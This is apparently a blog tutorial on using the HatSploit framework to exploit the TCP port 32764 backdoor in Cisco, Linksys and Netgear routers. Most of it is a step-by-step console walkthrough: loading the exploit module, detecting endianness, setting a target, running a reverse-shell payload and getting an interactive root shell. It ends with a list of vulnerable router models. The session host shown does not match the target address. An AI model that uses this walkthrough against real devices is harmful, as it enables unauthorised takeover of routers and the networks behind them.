HatSploit is a powerful framework, so it has a lot of modules for exploiting popular models of routers, and Cisco is not an exclusion. So, I just wrote this article to help understand that HatSploit can be used also for entering IoT devices like Cisco WAP4410N.

A few years ago some security researchers found a critical remote code execution vulnerability that can be reached by sending trigger a request to the backdoor, placed in some popular models of routers.

Backdoor was found in Cisco devices like Cisco WAP4410N and Linksys WAG200G. Also, some brands - Netgear DGN2000, OpenWAG200, and LevelOne WBR3460B are vulnerable. This backdoor is a simple listener on port `32764` that allows disclosure credentials and execute commands on OS level.

HatSploit has few exploits that trigger backdoor and extracts credentials or execute commands leading to payload execution.

* `exploit/linux/multi/32764_code_execution` - Code execution/ Payload execution.
* `exploit/linux/multi/32764_credentials_disclosure` - Credentials disclosure.

## Practising

First, we need to select this module in HatSploit and configure options.

```
(hsf)> use exploit/linux/multi/32764_code_execution
[*] Using default payload linux/mipsbe/shell_reverse_tcp...
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> show options
 
Module Options (exploit/linux/multi/32764_code_execution):
 
    Option     Value                             Required    Description                        
    ------     -----                             --------    -----------                        
    BLINDER    no                                no          Use Blinder instead of payload.    
    LHOST      0.0.0.0                           yes         Local host to listen on.           
    LPORT      8888                              yes         Local port to listen on.           
    PAYLOAD    linux/mipsbe/shell_reverse_tcp    yes         Payload to use.                    
    RHOST                                        yes         Remote host.                       
 
 
Payload Options (linux/mipsbe/shell_reverse_tcp):
 
    Option    Value            Required    Description           
    ------    -----            --------    -----------           
    CBHOST    192.168.2.110    yes         Connect-back host.    
    CBPORT    8888             yes         Connect-back port.    
 
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

The module has `linux/mipsbe/shell_reverse_tcp` payload pre-configured, so we do not need to set up it manually. Now we need to set our target, for me, it will be my home router - `192.168.2.1`.

Also we need to check target's endian, `little` - means `le` at the end of payload's platform, `big` - means `be` at the and of payload's platform. For example, for platform with `big` endian we use `linux/mipsbe/shell_reverse_tcp`, but for platform with `little` endian we use `linux/mipsle/shell_reverse_tcp`. Pretty easy!

HatSploit's module `exploit/linux/multi/32764_code_execution` has command for this purpose - `get_endian`.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> get_endian 192.168.2.1
[*] Detecting endian...
[i] Endian detected: big
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

So, my router has platform with `big` endian, so I should use `linux/mipsbe/shell_reverse_tcp`.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> set rhost 192.168.2.1
[i] RHOST ==> 192.168.2.1
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> run
[*] Exploiting 192.168.2.1...
[*] Sending payload stage...      
[*] Listening on port 8888...
[*] Executing payload...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

Exploit completed and we got our session.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host           Port    Latitude      Longitude    
    --    --------    ----     ----           ----    --------      ---------    
    0     linux       shell    192.168.1.2    8888    [redacted]    [redacted]  
 
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

ash -i
ash: can't access tty; job control turned off


BusyBox v1.1.0 (2010.04.12-03:58+0000) Built-in shell (ash)
Enter 'help' for a list of built-in commands.

[VAP0 @ wap797356]# ls /
ls /
var
usr
tmp
sbin
root
proc
lost+found
lib
etc
dev
bin
[VAP0 @ wap797356]#
```

## Vulnerable devices

- Linksys WAG120N
- Netgear DG834B V5.01.14
- Netgear DGN2000 1.1.1, 1.1.11.0, 1.3.10.0, 1.3.11.0, 1.3.12.0
- Netgear WPNT834
- OpenWAG200
- Cisco RVS4000 fwv 2.0.3.2 & 1.3.0.5
- Cisco WAP4410N
- Cisco WRVS4400N
- Cisco WRVS4400N
- Diamond DSL642WLG / SerComm IP806Gx v2 TI
- LevelOne WBR3460B
- Linksys RVS4000 Firmware V1.3.3.5
- Linksys WAG120N
- Linksys WAG160n v1 and v2
- Linksys WAG200G
- Linksys WAG320N
- Linksys WAG54G2
- Linksys WAG54GS
- Linksys WRT350N v2 fw 2.00.19
- Linksys WRT300N fw 2.00.17
- Netgear DG834[0, GB, N, PN, GT] version < 5
- Netgear DGN1000
- Netgear DGN1000[B] N150
- Netgear DGN2000B
- Netgear DGN3500
- Netgear DGND3300
- Netgear DGND3300Bv2 fwv 2.1.00.53_1.00.53GR
- Netgear DM111Pv2
- Netgear JNR3210